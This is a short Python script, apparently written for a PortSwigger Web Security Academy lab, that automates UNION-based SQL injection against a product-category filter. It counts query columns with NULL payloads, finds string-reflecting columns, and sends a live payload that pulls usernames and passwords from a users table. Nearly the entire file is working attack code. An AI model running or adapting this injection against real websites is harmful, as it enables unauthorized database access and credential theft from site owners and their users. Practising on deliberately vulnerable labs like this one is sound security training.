"""
This script is designed to determine the number of columns in a SQL query and identify which columns can accept string data.
The script can be used to extract data from the database by crafting a UNION SELECT statement that retrieves specific columns (e.g., username and password) from a target table (e.g., users).
"""
import requests

# * The `get_columns_union` function iteratively tests the number of columns by injecting a UNION SELECT statement with increasing numbers of NULL values until it no longer causes an error. 
def get_columns_union(field):
    cols=1
    while True:
        payload = f"' UNION SELECT null{', null'*(cols-1)} -- "
        response = session.get(url + field + payload)
        if 'Internal Server Error' not in response.text:
            print(f"Number of columns: {cols}")
            break
        cols += 1
    return cols

# * The `check_columns` function then tests each column by injecting a string value ('a') into each column position to see if it is reflected in the response, indicating that the column can accept string data.
def check_columns(n, field):
    for i in range(1, n+1):
        payload = "' UNION SELECT " + ", ".join(["null"]*(i-1) + ["'a'"] + ["null"]*(n-i)) + " -- "
        response = session.get(url + field + payload)
        if 'a' in response.text:
            print(f"Column {i} is a string column.")
        else:
            print(f"Column {i} is not a string column.")

session = requests.session()
url = 'https://0aa7009604ff50f881ccacae0036004f.web-security-academy.net/'
field = 'filter?category='
# cols = get_columns_union(field)
# check_columns(cols, field)

# payload = "' UNION SELECT table_name, null FROM information_schema.tables -- "
payload = "' UNION SELECT username, password from users -- "
response = session.get(url + field + payload)
print(response.text)
